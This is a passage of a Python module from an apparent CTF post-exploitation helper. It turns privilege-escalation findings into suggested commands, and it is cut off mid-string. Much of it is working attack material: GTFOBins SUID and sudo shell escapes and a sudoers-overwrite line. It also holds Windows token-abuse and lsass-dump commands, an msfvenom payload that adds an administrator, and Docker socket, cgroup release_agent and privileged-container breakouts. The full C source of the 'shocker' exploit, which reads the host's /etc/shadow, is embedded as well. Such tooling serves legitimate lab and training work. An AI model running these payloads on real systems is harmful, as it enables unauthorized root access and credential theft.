"""
Quêtes après l'accès initial : chaque piste devient une mission à valider, façon RPG.

Le but : après avoir obtenu un shell, ne jamais laisser le joueur sans « prochaine action ».
Une ligne principale (pied dans la place → user.txt → élévation → root.txt) donne le cap, et des
quêtes secondaires, nées de la sonde PrivEsc et des identifiants trouvés, disent quoi tenter et
avec quelle commande — que le joueur valide toujours avant de l'envoyer dans le shell.

Les quêtes sont recalculées à chaque fois à partir de l'état : rien n'est dupliqué dans le
state.json, seules la sonde (`state.privesc`) et les cases cochées/masquées à la main y vivent.
"""

from __future__ import annotations

import hashlib
import re
import shlex
from urllib.parse import parse_qsl, urlsplit

from chocoscan import adpaths, logins, versions, wordlists
from chocoscan.postexploit import GTFOBINS_REF, scan_host_software, section, watch_command
from chocoscan.postexploit import _gtfo_key as gtfo_key
from chocoscan.workspace import State

# ── Signaux lus dans le journal et les shells ────────────────────────────────

_USER_FLAG = re.compile(r"(?i)user\.txt|local\.txt")
_ROOT_FLAG = re.compile(r"(?i)root\.txt|proof\.txt|administrator")
_USER_NAME = re.compile(r"(?i)\buser\b")
_ROOT_NAME = re.compile(r"(?i)\b(?:root|admin|system)\b")


def _flag_kind(entry) -> str:
    """« user » ou « root » pour une entrée de flag, d'après son nom puis sa phase ; sinon « flag ».

    Un Fortress ou un Pro Lab en a beaucoup : un flag sans nom ne dit pas où on en est sur la machine.
    """
    label = f"{entry.text} {entry.detail}"
    if _ROOT_FLAG.search(label) or _ROOT_NAME.search(entry.text):
        return "root"
    if _USER_FLAG.search(label) or _USER_NAME.search(entry.text):
        return "user"
    return "root" if entry.phase == "post" else "flag"


def _signals(state: State, sessions: list[dict]) -> dict:
    journal = state.journal or []
    flags = [e for e in journal if e.kind == "flag"]
    flag_kinds = {_flag_kind(e) for e in flags}
    connected = [s for s in sessions if s.get("connected") or s.get("alive")]
    return {
        "shell": bool(connected) or any(e.kind in ("foothold", "privesc") for e in journal),
        "root_shell": any(e.kind == "privesc" for e in journal),
        "user_flag": "user" in flag_kinds,
        "root_flag": "root" in flag_kinds,
        "probed": bool((state.privesc or {}).get("ts")),
        "linux": not (state.privesc or {}).get("os", "linux").startswith("win"),
    }


# ── Ligne principale ─────────────────────────────────────────────────────────

def _main_line(sig: dict) -> list[dict]:
    tty = ("python3 -c 'import pty;pty.spawn(\"/bin/bash\")'" if sig["linux"]
           else "powershell -nop -ep bypass")
    steps = [
        ("foothold", "Prendre pied sur la machine", "Un shell est reçu et stable.",
         sig["shell"], "", ""),
        ("stabilize", "Stabiliser le shell (TTY)", "Un vrai TTY : flèches, Ctrl+C, tabulation.",
         sig["probed"] or sig["user_flag"] or sig["root_flag"], tty if sig["linux"] else "", ""),
        ("user", "Lire le flag utilisateur", "Trouver et lire user.txt.",
         sig["user_flag"], "cat $(find / -name user.txt 2>/dev/null | head -1)" if sig["linux"]
         else "type C:\\Users\\*\\Desktop\\user.txt", ""),
        ("privesc", "Élever les privilèges", "Passer à root (ou SYSTEM/Administrateur).",
         sig["root_shell"] or sig["root_flag"], "", ""),
        ("root", "Lire le flag root", "Lire root.txt (ou proof.txt).",
         sig["root_flag"], "cat /root/root.txt" if sig["linux"]
         else "type C:\\Users\\Administrator\\Desktop\\root.txt", ""),
    ]
    # Une étape reste « en cours » tant que la précédente n'est pas finie : le cap est clair.
    out, prev_done = [], True
    for cat, title, why, done, cmd, ref in steps:
        out.append({"id": f"main:{cat}", "line": "main", "cat": cat, "title": title, "why": why,
                    "status": "done" if done else "todo", "severity": "info",
                    "current": prev_done and not done, "command": cmd, "ref": ref, "auto": True})
        prev_done = prev_done and done
    return out


# ── Quêtes secondaires : d'une piste PrivEsc à une commande ───────────────────

# Exploitation par binaire, quand le même geste marche en SUID et en sudo.
GTFO_SUID = {
    "bash": "{p} -p", "sh": "{p} -p", "dash": "{p} -p",
    "find": "{p} . -exec /bin/sh -p \\; -quit", "env": "{p} /bin/sh -p",
    "vim": "{p} -c ':py3 import os; os.execl(\"/bin/sh\", \"sh\", \"-pc\", \"reset; exec sh -p\")'",
    "nmap": "echo 'os.execute(\"/bin/sh\")' > /tmp/x.nse && {p} --script=/tmp/x.nse",
    "python3": "{p} -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'",
    "python": "{p} -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'",
    "perl": "{p} -e 'exec \"/bin/sh\";'", "awk": "{p} 'BEGIN {{system(\"/bin/sh\")}}'",
    "less": "{p} /etc/profile  # puis !/bin/sh", "more": "{p} /etc/profile  # puis !/bin/sh",
    # SUID cp s'exécute en root : la copie lit un fichier privilégié (chmod +s par l'utilisateur
    # échouerait, la copie appartient à root). On récupère /etc/shadow pour casser le hash root.
    "cp": "{p} /etc/shadow /tmp/.s 2>/dev/null && cat /tmp/.s   # hash root -> john/hashcat",
    "tar": "{p} -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh",
}
GTFO_SUDO = {
    "find": "sudo {p} . -exec /bin/sh \\; -quit", "env": "sudo {p} /bin/sh",
    "vim": "sudo {p} -c ':!/bin/sh'",
    # --interactive a disparu de nmap il y a longtemps : la technique actuelle passe par un script NSE
    "nmap": "echo 'os.execute(\"/bin/sh\")' > /tmp/x.nse && sudo {p} --script=/tmp/x.nse",
    "python3": "sudo {p} -c 'import os;os.system(\"/bin/sh\")'",
    "python": "sudo {p} -c 'import os;os.system(\"/bin/sh\")'",
    "perl": "sudo {p} -e 'exec \"/bin/sh\";'", "awk": "sudo {p} 'BEGIN {{system(\"/bin/sh\")}}'",
    "less": "sudo {p} /etc/profile  # puis !/bin/sh", "more": "sudo {p} /etc/profile  # puis !/bin/sh",
    "man": "sudo {p} man  # puis !/bin/sh", "bash": "sudo {p}", "sh": "sudo {p}",
    "ssh": "sudo {p} -o ProxyCommand=';/bin/sh 0<&2 1>&2' x   # échappement via ProxyCommand",
    "tee": "echo 'ALL ALL=(ALL) NOPASSWD:ALL' | sudo {p} -a /etc/sudoers",
    "tar": "sudo {p} -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh",
    # nginx démarré en root avec une config qui sert tout le système de fichiers (technique
    # GTFOBins) : on récupère root.txt via un port d'écoute temporaire, sans toucher à la cible.
    "nginx": "TF=$(mktemp); printf 'user root;worker_processes 1;pid /tmp/n.pid;events {{}}\\n"
             "http {{server {{listen 4444;root /;autoindex on;}}}}\\n' > $TF && sudo {p} -c $TF "
             "&& curl -s http://127.0.0.1:4444/root/root.txt",
}
_BIN_IN_TITLE = re.compile(r"\b([A-Za-z][\w.+-]*)\b")
# systemctl/journalctl ouvrent un pager (less) à l'affichage, quel que soit l'argument : même
# quand sudoers fixe une commande précise (« status trail.service »), l'échappement marche
# toujours sur CETTE invocation permise — contrairement à python3/perl, qui ont besoin de
# changer d'argument pour obtenir un shell.
PAGER_SUDO_BINS = frozenset({"systemctl", "journalctl"})

# cap_setuid : la commande dépend du langage du binaire (contrairement à sudo/SUID, le
# binaire tourne déjà sans sudo ni bit -s, la capability suffit à passer root).
CAP_SETUID_CMD = {
    "python3": "{p} -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'",
    "python": "{p} -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'",
    "perl": "{p} -e 'use POSIX qw(setuid); POSIX::setuid(0); exec \"/bin/sh\";'",
    "ruby": "{p} -e 'Process::Sys.setuid(0); exec \"/bin/sh\"'",
    "php": "{p} -r 'posix_setuid(0); system(\"/bin/sh\");'",
}


def _finding_command(f: dict) -> str:
    """La commande concrète à tenter pour une piste du triage PrivEsc (sinon vide)."""
    kind, title = f.get("kind", ""), f.get("title", "")
    words_ev = f.get("evidence", "").split()
    path = shlex.quote(words_ev[0]) if words_ev and words_ev[0].startswith("/") else ""
    if kind == "incron" and len(words_ev) > 2:
        script = shlex.quote(words_ev[2])
        return f"ls -ld {path} {script}; cat {script}"
    if kind == "writable-trigger" and path:
        return (f"ls -l {path}; grep -rn -- {path} /etc/crontab /etc/cron.d /etc/systemd/system "
                "/lib/systemd/system /etc/init.d /etc/incron.d 2>/dev/null")
    if kind == "root-debug":
        port = re.search(r", port (\d+)$", title)
        if not port:
            return "ss -ltnp 2>/dev/null"
        listing = f"ss -ltnp 2>/dev/null | grep -w {port[1]}"
        if re.search(r" : node(?:js)?,", title):                 # Node dit lui-même ce qu'il expose
            listing += f"; curl -s http://127.0.0.1:{port[1]}/json/list"
        return listing
    if kind == "root-process":
        program = f.get("title", "").split(" : ", 1)[-1]
        prog = shlex.quote(program)
        if program.endswith((".sh", ".py", ".pl", ".rb", ".js", ".php", ".lua")):
            return f"ls -l {prog}; cat {prog}"
        return f"ls -l {prog}; timeout 3 {prog} --version 2>&1 | head -n 5"
    if kind == "suid-perso" and path:
        return f"ls -l {path}; file {path}; strings {path} | head -n 60"
    if kind == "root-group":
        return ("find / \\( -path /proc -o -path /sys \\) -prune -o -user root -group root -perm -020 ! -perm -002 ! -type l "
                "-exec ls -ld {} + 2>/dev/null | head -n 40; cat /etc/sudoers /etc/sudoers.d/* 2>/dev/null | "
                "grep -vE '^(#|$)'; grep NoNewPrivs /proc/self/status")
    if kind == "no-new-privs":
        return "grep NoNewPrivs /proc/self/status; ps -eo user,args 2>/dev/null | grep '^root' | head -n 30"
    if kind == "group" and "docker" in title:
        return "docker run -v /:/mnt --rm -it alpine chroot /mnt sh"
    # NOEXEC dans sudoers neutralise les échappements shell : ne pas proposer de commande fausse.
    if kind == "sudo" and "NOEXEC" in f.get("why", ""):
        return ("# sudoers impose NOEXEC : pas de shell via ce binaire. "
                "Exploite sa fonction propre (lire/écrire un fichier privilégié).")
    # Seule la commande autorisée compte : « (ALL : ALL) » est le contexte utilisateur/groupe,
    # presque toujours présent même quand sudo n'autorise qu'un seul binaire (ex. systemctl, nginx).
    # Chercher « ALL » dans tout le titre prenait ce contexte pour un accès root complet.
    if kind == "sudo" and re.match(r"(?i)^sudo (?:NOPASSWD: )?ALL \(", title):
        return "sudo su -   # accès sudo complet (ALL) : shell root direct"
    if kind in ("sudo", "suid"):
        table = GTFO_SUDO if kind == "sudo" else GTFO_SUID
        pagers = PAGER_SUDO_BINS if kind == "sudo" else ()
        # sudo sans argument fixé (juste le binaire) : exploitable comme en SUID. Avec un
        # argument (un script précis), sudoers restreint à CE script : pas de GTFOBins générique.
        # Exception : un joker juste après le binaire (« /usr/bin/ssh * ») laisse les arguments
        # libres, donc l'échappement GTFOBins reste possible — mais pas « python3 script.py * »,
        # où le script est figé et seuls SES arguments sont libres.
        bare = (kind == "suid" or len(words_ev) == 1
                or (len(words_ev) == 2 and words_ev[1] == "*"))
        raw_bin, key = "", ""
        for w in reversed(_BIN_IN_TITLE.findall(title)):
            # Le titre ne garde que le nom du binaire, parfois versionné (python3.11,
            # vim.basic, php8.2…) : mot tel quel, puis forme normalisée (_gtfo_key).
            k = w.lower() if (w.lower() in table or w.lower() in pagers) else gtfo_key(w)
            if k in table or k in pagers:
                raw_bin, key = w, k
                break
        if key in pagers:
            allowed = f.get("evidence", "").strip() or raw_bin
            return f"sudo {allowed}   # un pager (less) s'ouvre : tape !/bin/sh pour un shell root"
        if not bare:
            key = ""           # argument fixé : pas de GTFOBins générique (le pager est traité au-dessus)
        if key:
            p = (f.get("evidence", "").strip().split()[0] if kind == "suid" and f.get("evidence", "").startswith("/")
                 else raw_bin)
            return table[key].format(p=p)
        if kind == "sudo":
            name = path.strip("'").rsplit("/", 1)[-1]
            if path and name not in GTFOBINS_REF:                 # script ou programme maison
                # binaire maison (ni script nommé, ni dossier système) : sa version dit plus que son contenu
                plain = path.strip("'")
                if "." not in name and plain.startswith(("/usr/bin/", "/usr/sbin/", "/bin/", "/sbin/")):
                    # programme de la distribution : sa version (CVE) et son aide (option qui charge ton fichier)
                    return (f"ls -l {path}; {path} --version 2>&1 | head -n 5; "
                            f"{path} --help 2>&1 | head -n 40")
                if "." not in name:
                    return f"ls -l {path}; file -b {path} | grep -q text && cat {path} || {path} --version 2>&1 | head -n 5"
                return f"ls -l {path}; cat {path}"
            return "sudo -l   # puis exploiter l'entrée (voir GTFOBins)"
    if kind == "capability" and "cap_setuid" in title:
        raw = (_BIN_IN_TITLE.findall(title) or [""])[0]
        key = gtfo_key(raw) or raw.lower()
        if key in CAP_SETUID_CMD:
            return CAP_SETUID_CMD[key].format(p=raw)
        return f"{raw} ...   # binaire avec cap_setuid : à adapter pour lui faire exécuter un shell"
    if kind == "socket":
        return "docker -H unix:///var/run/docker.sock run -v /:/mnt --rm -it alpine chroot /mnt sh"
    if kind == "file":
        return "openssl passwd -1 -salt x pass  # puis ajoute une ligne root dans /etc/passwd"
    return ""


# ── Quêtes Windows : d'un privilège / d'une piste winPEAS à une commande ──────

# Privilèges de token (whoami /priv / whoami /all). Les binaires d'exploitation
# (GodPotato, PrintSpoofer, procdump…) se déposent sur la cible via le hub de
# fichiers. <…> marque ce que le joueur complète d'après le triage.
WIN_PRIV_CMD: dict[str, str] = {
    "SeImpersonatePrivilege":
        '.\\GodPotato.exe -cmd "cmd /c whoami"   # ou: .\\PrintSpoofer64.exe -i -c cmd',
    "SeAssignPrimaryTokenPrivilege":
        '.\\PrintSpoofer64.exe -i -c cmd   # ou GodPotato / SweetPotato',
    "SeBackupPrivilege":
        "reg save HKLM\\SAM sam\nreg save HKLM\\SYSTEM system   "
        "# puis: impacket-secretsdump -sam sam -system system LOCAL",
    "SeRestorePrivilege":
        'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Services\\<svc>" /v ImagePath '
        '/t REG_EXPAND_SZ /d "C:\\chemin\\payload.exe" /f   '
        "# SeRestore : écrase le binaire d'un service système, puis redémarre-le",
    "SeDebugPrivilege":
        "procdump64.exe -accepteula -ma lsass.exe lsass.dmp   "
        "# puis (hors ligne): pypykatz lsa minidump lsass.dmp",
    "SeTakeOwnershipPrivilege":
        "takeown /f C:\\Windows\\System32\\<cible>\n"
        "icacls C:\\Windows\\System32\\<cible> /grant <ton_utilisateur>:F",
    "SeLoadDriverPrivilege":
        "EOPLOADDRIVER.exe System\\CurrentControlSet\\<clé> C:\\chemin\\capcom.sys   "
        "# charge un pilote noyau signé vulnérable",
    "SeManageVolumePrivilege":
        ".\\SeManageVolumeExploit.exe   "
        "# octroie l'accès complet à C:\\, puis dépose une DLL dans un chemin SYSTEM",
}

# Pistes winPEAS / configuration (clés = titres produits par WINPEAS_CHECKS).
WIN_CHECK_CMD: dict[str, str] = {
    "AlwaysInstallElevated":
        "msiexec /quiet /qn /i C:\\Windows\\Temp\\x.msi   # à préparer sur ta machine puis déposer : "
        'msfvenom -p windows/x64/exec CMD="net localgroup administrators <ton_utilisateur> /add" -f msi -o x.msi',
    "Service modifiable":
        "sc.exe qc <service>\n"              # sc.exe : « sc » seul est Set-Content en PowerShell
        'sc.exe config <service> binPath= "cmd /c net localgroup administrators <ton_utilisateur> /add"\n'
        "sc.exe stop <service>\nsc.exe start <service>",
    "Chemin de service sans guillemets":
        "sc.exe qc <service>   "
        "# dépose un .exe dans un dossier parent écrivable du chemin non cité (ex: C:\\Program.exe)",
    "Tâche planifiée modifiable":
        'schtasks /query /fo LIST /v | findstr /i "<tâche>"   '
        "# remplace le binaire de la tâche si son dossier est écrivable",
    "AutoLogon Windows":
        'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon" '
        "/v DefaultPassword",
    "Fichier Unattend / Sysprep":
        "type C:\\Windows\\Panther\\Unattend.xml\n"
        "type C:\\Windows\\System32\\Sysprep\\unattend.xml",
}

# Pistes winPEAS orientées identifiants plutôt qu'exécution directe : catégorie « creds ».
_WIN_CRED_CHECKS = frozenset({"AutoLogon Windows", "Fichier Unattend / Sysprep"})


def _windows_command(f: dict) -> str:
    """La commande concrète à tenter pour une piste du triage PrivEsc Windows (sinon vide)."""
    kind, title = f.get("kind", ""), f.get("title", "")
    if kind == "priv":
        return WIN_PRIV_CMD.get(title, "")
    if kind == "winpeas":
        return WIN_CHECK_CMD.get(title, "")
    return ""


def _windows_cat(f: dict) -> str:
    """Catégorie (icône) d'une quête Windows : « creds » pour les pistes à identifiants."""
    return "creds" if f.get("title", "") in _WIN_CRED_CHECKS else "privesc"


# Détections propres aux quêtes, lues section par section dans la sortie brute de la sonde.
_CONTAINER = re.compile(r"(?i)/\.dockerenv|/\.containerenv|docker|kubepods|containerd|lxc")
_DOCKER_SOCK = re.compile(r"/(?:var/)?run/docker\.sock\b")
_HOST_DISK = re.compile(r"^(?:sd[a-z]|vd[a-z]|nvme\d|xvd[a-z])\w*$")
_CAP_SYS_ADMIN = 1 << 21
_CAP_DAC_READ_SEARCH = 1 << 2
_CAP_SYS_MODULE = 1 << 16
_ESCAPE_REF = ("https://book.hacktricks.xyz/linux-hardening/privilege-escalation/"
               "docker-security/docker-breakout-privilege-escalation")
_CAPS_REF = "https://book.hacktricks.xyz/linux-hardening/privilege-escalation/linux-capabilities"
# shocker (Sebastian Krahmer, 2014) : CAP_DAC_READ_SEARCH seule suffit à lire n'importe quel fichier de
# l'hôte via open_by_handle_at(), sans socket Docker ni disque hôte visible. Source originale conservée
# (en-tête d'attribution comprise), seul /.dockerinit (retiré de Docker depuis longtemps) est remplacé
# par /.dockerenv pour fonctionner sur un conteneur moderne. Compilation testée (cc -std=c99 -O2 -static).
_SHOCKER_C = r"""/* shocker: docker PoC VMM-container breakout (C) 2014 Sebastian Krahmer
 *
 * Demonstrates that any given docker image someone is asking
 * you to run in your docker setup can access ANY file on your host,
 * e.g. dumping hosts /etc/shadow or other sensitive info, compromising
 * security of the host and any other docker VM's on it.
 *
 * docker using container based VMM: Sebarate pid and net namespace,
 * stripped caps and RO bind mounts into container's /. However
 * as its only a bind-mount the fs struct from the task is shared
 * with the host which allows to open files by file handles
 * (open_by_handle_at()). As we thankfully have dac_override and
 * dac_read_search we can do this. The handle is usually a 64bit
 * string with 32bit inodenumber inside (tested with ext4).
 * Inode of / is always 2, so we have a starting point to walk
 * the FS path and brute force the remaining 32bit until we find the
 * desired file (It's probably easier, depending on the fhandle export
 * function used for the FS in question: it could be a parent inode# or
 * the inode generation which can be obtained via an ioctl).
 * [In practise the remaining 32bit are all 0 :]
 *
 * $ cc -Wall -std=c99 -O2 shocker.c -static
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

struct my_file_handle {
	unsigned int handle_bytes;
	int handle_type;
	unsigned char f_handle[8];
};

void die(const char *msg)
{
	perror(msg);
	exit(errno);
}

void dump_handle(const struct my_file_handle *h)
{
	fprintf(stderr,"[*] #=%d, %d, char nh[] = {", h->handle_bytes,
	        h->handle_type);
	for (int i = 0; i < h->handle_bytes; ++i) {
		fprintf(stderr,"0x%02x", h->f_handle[i]);
		if ((i + 1) % 20 == 0)
			fprintf(stderr,"\n");
		if (i < h->handle_bytes - 1)
			fprintf(stderr,", ");
	}
	fprintf(stderr,"};\n");
}

int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle *oh)
{
	int fd;
	uint32_t ino = 0;
	struct my_file_handle outh = {
		.handle_bytes = 8,
		.handle_type = 1
	};
	DIR *dir = NULL;
	struct dirent *de = NULL;

	path = strchr(path, '/');

	// recursion stops if path has been resolved
	if (!path) {
		memcpy(oh->f_handle, ih->f_handle, sizeof(oh->f_handle));
		oh->handle_type = 1;
		oh->handle_bytes = 8;
		return 1;
	}
	++path;
	fprintf(stderr, "[*] Resolving '%s'\n", path);

	if ((fd = open_by_handle_at(bfd, (struct file_handle *)ih, O_RDONLY)) < 0)
		die("[-] open_by_handle_at");

	if ((dir = fdopendir(fd)) == NULL)
		die("[-] fdopendir");

	for (;;) {
		de = readdir(dir);
		if (!de)
			break;
		fprintf(stderr, "[*] Found %s\n", de->d_name);
		if (strncmp(de->d_name, path, strlen(de->d_name)) == 0) {
			fprintf(stderr, "[+] Match: %s ino=%d\n", de->d_name, (int)de->d_ino);
			ino = de->d_ino;
			break;
		}
	}

	fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");

	if (de) {
		for (uint32_t i = 0; i < 0xffffffff; ++i) {
			outh.handle_bytes = 8;
			outh.handle_type = 1;
			memcpy(outh.f_handle, &ino, sizeof(ino));
			memcpy(outh.f_handle + 4, &i, sizeof(i));

			if ((i % (1<<20)) == 0)
				fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de->d_name, i);
			if (open_by_handle_at(bfd, (struct file_handle *)&outh, 0) > 0) {
				closedir(dir);
				close(fd);
				dump_handle(&outh);
				return find_handle(bfd, path, &outh, oh);
			}
		}
	}

	closedir(dir);
	close(fd);
	return 0;
}

int main()
{
	char buf[0x1000];
	int fd1, fd2;
	struct my_file_handle h;
	struct my_file_handle root_h = {
		.handle_bytes = 8,
		.handle_type = 1,
		.f_handle = {0x02, 0, 0, 0, 0, 0, 0, 0}
	};

	fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014             [***]\n");

	// get a FS reference from something mounted in from outside
	if ((fd1 = open("/.dockerenv", O_RDONLY)) < 0)
		die("[-] open");

	if (find_handle(fd1, "/etc/shadow", &root_h, &h) <= 0)
		die("[-] Cannot find valid handle!");

	fprintf(stderr, "[!] Got a final handle!\n");
	dump_handle(&h);

	if ((fd2 = open_by_handle_at(fd1, (struct file_handle *)&h, O_RDONLY)) < 0)
		die("[-] open_by_handle");

	memset(buf, 0, sizeof(buf));
	if (read(fd2, buf, sizeof(buf) - 1) < 0)
		die("[-] read");

	fprintf(stderr, "[!] Win! /etc/shadow output follows:\n%s\n", buf);

	close(fd2); close(fd1);

	return 0;
}
"""
# Signaux ajoutés à la sonde (voir postexploit._container_escape_probe) : PID 1 (namespace PID
# partagé avec l'hôte), confinement seccomp/AppArmor, user namespaces non privilégiés, montages
# suspects hors des chemins habituels d'un conteneur.
_PID1_RE = re.compile(r"(?m)^PID1=(\S+)$")
_HOST_INIT = frozenset({"systemd", "init", "systemd-logind"})
_SECCOMP_RE = re.compile(r"(?m)^SECCOMP=Seccomp:\s*(\d)$")
_APPARMOR_RE = re.compile(r"(?m)^APPARMOR=(\S+)")
_USERNS_RE = re.compile(r"(?m)^USERNS=(\d+)$")
_MOUNT_RE = re.compile(r"(?m)^MOUNT=(/\S+)$")
_NSENTER_REF = "https://book.hacktricks.xyz/linux-hardening/privilege-escalation/docker-security/namespaces/pid-namespace"
# Versions corrigeant les évasions connues du runtime conteneur (comparaison numérique simple,
# un éventuel suffixe -rcN étant traité à part pour runc).
_RUNC_VER_RE = re.compile(r"(\d+)\.(\d+)\.(\d+)(?:-rc(\d+))?")
_CONTAINERD_VER_RE = re.compile(r"(\d+)\.(\d+)\.(\d+)")
# scan_host_software() ne garde que "\d+(\.\d+)+" (sans le suffixe -rcN) : trop imprécis pour
# distinguer CVE-2019-5736 (corrigée en 1.0.0-rc7) de CVE-2024-21626, d'où une lecture dédiée ici.
_RUNC_VERSION_LINE_RE = re.compile(r"(?i)\brunc version (\d+\.\d+\.\d+(?:-rc\d+)?)")


def _runc_cve(version: str) -> tuple[str, str, str] | None:
    """(cve, sévérité, pourquoi) si cette version de runc est vulnérable à une évasion connue."""
    m = _RUNC_VER_RE.search(version or "")
    if not m:
        return None
    major, minor, patch = int(m.group(1)), int(m.group(2)), int(m.group(3))
    rc = int(m.group(4)) if m.group(4) else None
    if (major, minor, patch) < (1, 0, 0) or ((major, minor, patch) == (1, 0, 0) and rc is not None and rc < 7):
        return ("CVE-2019-5736", "high",
                "Avant runc 1.0.0-rc7 : exécuter une commande dans ce conteneur (ou `docker exec`, "
                "si tu peux le déclencher) en écrasant /proc/self/exe permet de réécrire le binaire "
                "runc sur l'hôte et d'exécuter du code en root dès le prochain appel.")
    if (major, minor, patch) < (1, 1, 12):
        return ("CVE-2024-21626", "high",
                "Avant runc 1.1.12 : un working directory (WORKDIR/--workdir) contrôlé par l'image ou "
                "lu depuis /proc/self/fd fuit un descripteur de fichier de l'hôte, exploitable pour "
                "sortir du conteneur au prochain démarrage/exec.")
    return None


def _containerd_cve(version: str) -> tuple[str, str, str] | None:
    """(cve, sévérité, pourquoi) si cette version de containerd est vulnérable à CVE-2020-15257."""
    m = _CONTAINERD_VER_RE.search(version or "")
    if not m:
        return None
    major, minor, patch = int(m.group(1)), int(m.group(2)), int(m.group(3))
    if (major, minor, patch) < (1, 3, 9) or ((major, minor) == (1, 4) and patch < 3):
        return ("CVE-2020-15257", "medium",
                "containerd-shim écoute sur un socket Unix abstrait sans isolation : si ce conteneur "
                "partage le namespace réseau de l'hôte (--net=host) ou celui d'un pod avec un conteneur "
                "privilégié, ce socket permet d'exécuter des commandes en root sur l'hôte.")
    return None
_INTERNAL = re.compile(r"(?m)(?:^|\s)(?:127\.0\.0\.1|::1|localhost):(\d{2,5})\b")
_CRON_ROOT = re.compile(r"^(?:@\w+|(?:[\d*/,\-]+\s+){5})\s*root\s+(.+)$")
_CRON_INTERPRETERS = {"sh", "bash", "dash", "python", "python3", "python2", "perl", "php", "ruby", "node"}


def _cron_script(cmd: str) -> str | None:
    """Le script réellement exécuté, même lancé via un interpréteur (root ... /bin/bash /opt/x.sh) :
    sinon il n'était jamais repéré (seul « /bin/bash » était vu, et aussitôt écarté)."""
    for tok in cmd.split():
        if tok.startswith("-"):
            continue
        if tok.rsplit("/", 1)[-1] in _CRON_INTERPRETERS:
            continue
        return tok if tok.startswith("/") else None
    return None
_PASSWORD_HUNT = ('grep -rniE "(passw(or)?d|secret|token)[^=:]{0,3}[=:]" /var/www /opt /srv /home '
                  '2>/dev/null | head -n 40')


def _quest(qid: str, cat: str, severity: str, title: str, why: str, command: str) -> dict:
    return {"id": qid[:120], "line": "side", "cat": cat, "severity": severity, "title": title,
            "status": "todo", "auto": False, "why": why, "command": command, "ref": ""}


def _capeff(lines: list[str]) -> int:
    """Masque des capacités effectives lu dans la sonde (0 si absent)."""
    for line in lines:
        m = re.search(r"CapEff:\s*([0-9a-fA-F]+)", line)
        if m:
            try:
                return int(m.group(1), 16)
            except ValueError:
                return 0
    return 0


def _container_quests(raw: str, findings: list[dict]) -> list[dict]:
    """Dans un conteneur : repérer par où sortir (socket, privilèges, disque de l'hôte) et en faire des quêtes.
    Sinon, une quête d'orientation dit quoi tenter ensuite (variables d'environnement, passerelle de l'hôte)."""
    lines = section(raw, "CONTAINER")
    # La ligne du socket ne prouve rien : un hôte qui fait tourner Docker l'a aussi.
    if not any(_CONTAINER.search(l) for l in lines if not _DOCKER_SOCK.search(l)):
        return []
    out = []
    # Socket Docker monté dans le conteneur : l'API du démon suffit à sortir (sauf si le triage l'a déjà vu).
    sock = next((l for l in lines if _DOCKER_SOCK.search(l) and l.strip()[:1] == "s"), "")
    if sock and not any(f.get("kind") == "socket" for f in findings):
        path = _DOCKER_SOCK.search(sock).group(0)
        q = _quest("side:container-sock", "pivot", "high", "Socket Docker monté dans le conteneur",
                   "Le socket du démon est accessible : lance un conteneur qui monte le disque de l'hôte "
                   "pour en devenir root.",
                   f"docker -H unix://{path} run -v /:/mnt --rm -it alpine chroot /mnt sh")
        q["ref"] = _ESCAPE_REF
        out.append(q)
    # Conteneur privilégié (CAP_SYS_ADMIN) ou disque de l'hôte visible : monter la partition système.
    caps = _capeff(lines)
    disks = [l.strip() for l in lines if _HOST_DISK.match(l.strip())]
    if caps & _CAP_SYS_ADMIN or disks:
        why = ("Le conteneur a CAP_SYS_ADMIN (lancé en --privileged)" if caps & _CAP_SYS_ADMIN
               else "Un disque de l'hôte est visible dans /dev")
        if disks:
            why += " : " + ", ".join("/dev/" + d for d in disks[:3])
        why += ". Monte la partition système de l'hôte puis chroot dessus pour devenir root."
        q = _quest("side:container-priv", "pivot", "high",
                   "Conteneur privilégié : monter le disque de l'hôte", why,
                   "fdisk -l; mount /dev/sda1 /mnt && chroot /mnt sh   # adapte /dev/sdaN (voir fdisk -l)")
        q["ref"] = _ESCAPE_REF
        out.append(q)
    # CAP_SYS_ADMIN seule suffit, même sans --privileged et sans disque hôte visible : monter sa
    # propre hiérarchie cgroup v1 et détourner release_agent pour faire exécuter une commande par l'hôte.
    if caps & _CAP_SYS_ADMIN:
        q = _quest("side:container-cgroup", "pivot", "high",
                   "CAP_SYS_ADMIN : évasion par cgroup release_agent",
                   "Capacité quasi-root sans avoir besoin d'un disque hôte visible ni du socket Docker : "
                   "monte ta propre hiérarchie cgroup v1 et fais pointer son release_agent vers un script "
                   "que l'hôte exécutera pour toi en root.",
                   "mkdir -p /tmp/cgrp && mount -t cgroup -o memory cgroup /tmp/cgrp && mkdir -p /tmp/cgrp/x "
                   "&& echo 1 > /tmp/cgrp/x/notify_on_release && host_path=$(sed -n "
                   "'s/.*\\perdir=\\([^,]*\\).*/\\1/p' /etc/mtab) && echo \"$host_path/cmd\" > /tmp/cgrp/release_agent "
                   "&& printf '#!/bin/sh\\nps aux > %s/output\\n' \"$host_path\" > /cmd && chmod a+x /cmd "
                   "&& sh -c \"echo \\$\\$ > /tmp/cgrp/x/cgroup.procs\" && sleep 1 && cat /output   "
                   "# cgroup v1 requis ; adapte le contrôleur si « memory » est déjà pris")
        q["ref"] = _ESCAPE_REF
        out.append(q)
    # CAP_SYS_MODULE : la capacité la plus directe de toutes, root instantané sur l'hôte (noyau partagé).
    if caps & _CAP_SYS_MODULE:
        q = _quest("side:container-sys-module", "pivot", "high",
                   "CAP_SYS_MODULE : charge un module noyau, root direct sur l'hôte",
                   "Le noyau est partagé avec l'hôte : un module noyau (insmod) compilé pour sa version "
                   "exacte (uname -r) exécute du code en espace noyau dès son chargement, ce qui donne "
